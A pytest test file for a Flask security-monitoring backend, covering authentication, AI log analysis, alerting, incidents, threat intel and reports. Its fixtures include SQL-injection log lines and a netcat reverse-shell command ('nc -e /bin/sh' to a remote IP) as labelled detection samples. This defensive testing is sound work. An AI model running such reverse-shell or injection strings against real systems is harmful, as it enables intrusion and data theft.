import os
import sys
import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..', 'backend'))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..'))

from app import create_app, db
from app.models import Role, RoleName, AccountStatus, Organisation, User, UserRole


@pytest.fixture
def app():
    os.environ['FLASK_ENV'] = 'testing'
    os.environ['DATABASE_URL'] = 'sqlite:///:memory:'
    os.environ['JWT_SECRET_KEY'] = 'test-secret'

    app = create_app('testing')
    with app.app_context():
        db.create_all()
        for role_name, desc in [
            (RoleName.SUPER_ADMIN, 'Super admin'),
            (RoleName.ORG_ADMIN, 'Org admin'),
            (RoleName.SECURITY_ANALYST, 'Security analyst'),
            (RoleName.SOC_VIEWER, 'SOC viewer'),
        ]:
            db.session.add(Role(name=role_name, description=desc))
        db.session.commit()
        yield app
        db.drop_all()


@pytest.fixture
def client(app):
    return app.test_client()


@pytest.fixture
def admin_headers(client):
    res = client.post('/api/auth/register', json={
        'full_name': 'Alice Admin',
        'organisation_name': 'CyberSec Corp',
        'email': 'alice@cybersec.local',
        'password': 'StrongPass123!',
        'confirm_password': 'StrongPass123!',
    })
    assert res.status_code == 201
    token = res.get_json()['access_token']
    return {'Authorization': f'Bearer {token}'}


def test_unknown_email_login_does_not_crash_audit(client):
    res = client.post('/api/auth/login', json={
        'email': 'nobody@example.com',
        'password': 'SomePassword1!'
    })
    assert res.status_code == 401


def test_register_forgot_reset_and_refresh(client):
    reg = client.post('/api/auth/register', json={
        'full_name': 'Bob Sec',
        'organisation_name': 'ShieldOps',
        'email': 'bob@shieldops.local',
        'password': 'StrongPass123!',
        'confirm_password': 'StrongPass123!',
    })
    assert reg.status_code == 201
    refresh_token = reg.get_json()['refresh_token']

    ref = client.post('/api/auth/refresh', headers={'Authorization': f'Bearer {refresh_token}'})
    assert ref.status_code == 200
    assert 'access_token' in ref.get_json()

    fp = client.post('/api/auth/forgot-password', json={'email': 'bob@shieldops.local'})
    assert fp.status_code == 200
    reset_token = fp.get_json().get('reset_token')
    assert reset_token

    rp = client.post('/api/auth/reset-password', json={
        'token': reset_token,
        'new_password': 'NewStrongPass123!',
        'confirm_password': 'NewStrongPass123!',
    })
    assert rp.status_code == 200

    login_new = client.post('/api/auth/login', json={
        'email': 'bob@shieldops.local',
        'password': 'NewStrongPass123!',
    })
    assert login_new.status_code == 200


def test_ai_analyze_and_siem_pipeline(client, admin_headers):
    # Analyze SQLi + RCE logs and auto-create alerts
    ai_res = client.post('/api/ai/analyze', headers=admin_headers, json={
        'source': 'nginx-waf',
        'create_alerts': True,
        'logs': (
            '198.51.100.77 - - "GET /api/users?id=1 UNION SELECT username,password FROM users--" 403\n'
            '10.0.1.15 - - "GET /api/health HTTP/1.1" 200\n'
        ),
    })
    assert ai_res.status_code == 200
    ai_data = ai_res.get_json()
    assert ai_data['total_logs'] == 2
    assert ai_data['threats_detected'] >= 1
    assert len(ai_data['created_alert_ids']) >= 1

    alert_id = ai_data['created_alert_ids'][0]

    # Triage & escalate alert to incident
    triage = client.post(f'/api/alerts/{alert_id}/triage', headers=admin_headers)
    assert triage.status_code == 200

    esc = client.post(f'/api/alerts/{alert_id}/escalate', headers=admin_headers)
    assert esc.status_code == 201
    inc_id = esc.get_json()['incident']['id']
    assert esc.get_json()['incident']['ai_playbook']['containment_steps']

    # Update incident status
    upd = client.patch(f'/api/incidents/{inc_id}', headers=admin_headers, json={'status': 'contained'})
    assert upd.status_code == 200
    assert upd.get_json()['incident']['status'] == 'contained'

    # Threat intel create & lookup
    ioc_res = client.post('/api/threat-intel', headers=admin_headers, json={
        'ioc_type': 'ip',
        'value': '198.51.100.77',
        'threat_type': 'SQLi Attacker',
        'severity': 'high',
    })
    assert ioc_res.status_code == 201

    lookup = client.post('/api/threat-intel/lookup', headers=admin_headers, json={'value': '198.51.100.77'})
    assert lookup.status_code == 200
    assert lookup.get_json()['is_known_malicious'] is True
    assert len(lookup.get_json()['related_alerts']) >= 1

    # Generate and export report
    rep = client.post('/api/reports', headers=admin_headers, json={'report_type': 'executive_summary'})
    assert rep.status_code == 201
    rep_id = rep.get_json()['report']['id']

    csv_exp = client.get(f'/api/reports/{rep_id}/export?format=csv', headers=admin_headers)
    assert csv_exp.status_code == 200
    assert b'security_score' in csv_exp.data

    # Settings & Test AI
    st_f = client.patch('/api/settings', headers=admin_headers, json={
        'ai_provider': 'freellm',
        'freellm_base_url': 'http://127.0.0.1:3001/v1',
    })
    assert st_f.status_code == 200
    assert st_f.get_json()['settings']['ai_provider'] == 'freellm'

    st = client.patch('/api/settings', headers=admin_headers, json={'ai_provider': 'local', 'anomaly_threshold': 55})
    assert st.status_code == 200
    assert st.get_json()['settings']['anomaly_threshold'] == 55

    tai = client.post('/api/settings/test-ai', headers=admin_headers)
    assert tai.status_code == 200
    assert tai.get_json()['active_mode'] == 'local_ml'

    # Dashboard stats
    dash = client.get('/api/dashboard/stats', headers=admin_headers)
    assert dash.status_code == 200
    assert dash.get_json()['metrics']['active_alerts'] >= 1

    # Model status & supervised training
    ms = client.get('/api/ai/model-status', headers=admin_headers)
    assert ms.status_code == 200
    assert ms.get_json()['model']['total_samples'] >= 20

    tr = client.post('/api/ai/train', headers=admin_headers, json={
        'from_alerts': True,
        'samples': [
            {'label': 'threat', 'log': 'nc -e /bin/sh 198.51.100.99 4444 reverse shell'},
            {'label': 'benign', 'log': 'systemd: Started session c4 of user deploy'},
        ],
    })
    assert tr.status_code == 200
    assert tr.get_json()['model']['samples_added'] >= 2


def test_delete_user_and_org(client, admin_headers):
    # Create user in org and delete it
    cu = client.post('/api/users', headers=admin_headers, json={
        'email': 'analyst@cybersec.local',
        'full_name': 'Analyst One',
        'role': 'security_analyst',
    })
    assert cu.status_code == 201
    uid = cu.get_json()['user']['id']

    du = client.delete(f'/api/users/{uid}', headers=admin_headers)
    assert du.status_code == 200


def test_upload_log_file_and_filter_alerts(client, admin_headers):
    import io
    sample_file = (
        b'Dec 14 02:41:12 web01 sshd[123]: Failed password for invalid user root from 185.220.101.44 port 22 ssh2\n'
        b'198.51.100.77 - - "GET /api/users?id=1 UNION SELECT password FROM users--" 403\n'
        b'10.0.1.15 - - "GET /api/health HTTP/1.1" 200\n'
    )
    up = client.post(
        '/api/ai/upload-logs',
        headers=admin_headers,
        data={'file': (io.BytesIO(sample_file), 'edge_auth.log'), 'create_alerts': 'true'},
        content_type='multipart/form-data',
    )
    assert up.status_code == 200
    up_data = up.get_json()
    assert up_data['filename'] == 'edge_auth.log'
    assert up_data['total_logs'] == 3
    assert up_data['threats_detected'] >= 2
    assert len(up_data['created_alert_ids']) >= 2

    # Filter alerts by category=injection & min_risk=70
    flt = client.get('/api/alerts?category=injection&min_risk=70', headers=admin_headers)
    assert flt.status_code == 200
    flt_data = flt.get_json()
    assert len(flt_data['alerts']) >= 1
    assert all(a['category'] == 'injection' and a['risk_score'] >= 70 for a in flt_data['alerts'])
    assert 'injection' in flt_data['facets']['categories']

